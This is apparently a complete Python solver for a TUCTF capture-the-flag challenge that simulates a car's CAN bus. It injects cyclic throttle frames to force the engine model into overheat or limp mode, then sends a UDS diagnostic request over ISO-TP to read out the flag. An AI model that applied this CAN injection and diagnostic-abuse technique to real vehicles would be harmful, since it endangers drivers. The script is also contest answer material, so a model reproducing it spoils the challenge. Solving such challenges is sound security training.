import os
import re
import socket
import struct
import time
from urllib.parse import urlparse

SEP = chr(35)


def parse_target():
    for key in ("CTF_TARGET_URL", "TARGET_URL"):
        val = os.environ.get(key, "").strip()
        if val:
            if "://" not in val:
                val = "tcp://" + val
            parsed = urlparse(val)
            if parsed.hostname and parsed.port:
                return parsed.hostname, int(parsed.port)
    host = os.environ.get("CTF_HOST", "").strip()
    port = os.environ.get("CTF_PORT", "").strip()
    if host and port:
        return host, int(port)
    chal_dir = os.environ.get("CTF_CHALLENGE_DIR", "").strip()
    if chal_dir:
        for rel in ("challenge/README.md", "README.md"):
            p = os.path.join(chal_dir, rel)
            if os.path.isfile(p):
                with open(p, "r", encoding="utf-8", errors="ignore") as f:
                    m = re.search(r"\bnc\s+([A-Za-z0-9._-]+)\s+(\d+)\b", f.read())
                    if m:
                        return m.group(1), int(m.group(2))
    return "chal.tuctf.com", 30005


def encode_pedals(throttle, brake, drive):
    word = (throttle & 0xFF) | ((brake & 0xFF) << 8) | ((drive & 0x1) << 16)
    return struct.pack("<Q", word).hex()


def decode_engine_status(data):
    if len(data) < 8:
        data = data + b"\x00" * (8 - len(data))
    word = struct.unpack("<Q", data[:8])[0]
    return {
        "EngineSpeed": word & 0xFFFF,
        "CoolantTemp": ((word >> 32) & 0xFF) - 40,
        "LimpMode": (word >> 50) & 0x1,
        "Overheat": (word >> 49) & 0x1,
    }


def recv_prompts(sock, count, marker=b"> "):
    buf = b""
    while not (buf.endswith(marker) and buf.count(marker) >= count):
        chunk = sock.recv(65536)
        if not chunk:
            raise EOFError("connection closed")
        buf += chunk
    return buf.decode("utf-8", errors="replace")


def send_batch(sock, cmds):
    payload = "".join(c + "\n" for c in cmds).encode("ascii")
    sock.sendall(payload)
    raw = recv_prompts(sock, len(cmds))
    return raw.split("> ")[: len(cmds)]


def parse_frames(text):
    frames = []
    for line in text.splitlines():
        st = line.strip()
        if st.startswith("(") and "[" in st and "]" in st:
            rest = st.split(")", 1)[1].strip()
            parts = rest.split()
            if len(parts) >= 3:
                arb_id = int(parts[0], 16)
                data = bytes.fromhex("".join(parts[2:]))
                frames.append((arb_id, data))
    return frames


def uds_isotp_request(sock, req_id, resp_id, req_bytes):
    sf = bytes([len(req_bytes)]) + req_bytes + b"\x00" * (7 - len(req_bytes))
    res = send_batch(sock, [f"send {req_id:03X}{SEP}{sf.hex()}"])[0]
    rx = [d for aid, d in parse_frames(res) if aid == resp_id]
    if not rx:
        return b""
    first = rx[0]
    pci = first[0] >> 4
    if pci == 0:
        return first[1 : 1 + (first[0] & 0x0F)]
    if pci == 1:
        total = ((first[0] & 0x0F) << 8) | first[1]
        buf = bytearray(first[2:8])
        expected_sn = 1
        while len(buf) < total:
            res2 = send_batch(sock, [f"send {req_id:03X}{SEP}3000000000000000"])[0]
            got = False
            for aid, d in parse_frames(res2):
                if aid == resp_id and (d[0] >> 4) == 2 and (d[0] & 0x0F) == (expected_sn & 0x0F):
                    buf.extend(d[1:8])
                    expected_sn += 1
                    got = True
            if not got:
                break
        return bytes(buf[:total])
    return first


def connect_bus(host, port):
    last_err = None
    for _ in range(8):
        try:
            sock = socket.create_connection((host, port), timeout=8.0)
            sock.settimeout(20.0)
            recv_prompts(sock, 1)
            return sock
        except (OSError, EOFError, TimeoutError) as err:
            last_err = err
            time.sleep(0.3)
    raise RuntimeError(f"failed to connect to {host}:{port}: {last_err}")


def solve():
    host, port = parse_target()
    pedals_hex = encode_pedals(100, 0, 0)
    sock = connect_bus(host, port)
    try:
        send_batch(
            sock,
            [
                "listen diag",
                f"cyclic 0C0{SEP}{pedals_hex} 20",
                "wait 26000",
            ],
        )
        for _ in range(10):
            _, sample, _ = send_batch(sock, ["listen 0C8", "wait 25", "listen diag"])
            eng_frames = [d for aid, d in parse_frames(sample) if aid == 0x0C8]
            if eng_frames:
                st = decode_engine_status(eng_frames[-1])
                if st["LimpMode"] == 1 or st["CoolantTemp"] >= 115:
                    break
            send_batch(sock, ["wait 2000"])

        resp = uds_isotp_request(sock, 0x7E0, 0x7E8, b"\x19\x02\xFF")
        text = resp.decode("ascii", errors="ignore")
        m = re.search(r"TUCTF\{[^}]+\}", text)
        if not m:
            raise RuntimeError(f"flag not found in UDS response: {resp.hex()}")
        return m.group(0)
    finally:
        sock.close()


if __name__ == "__main__":
    print(solve())
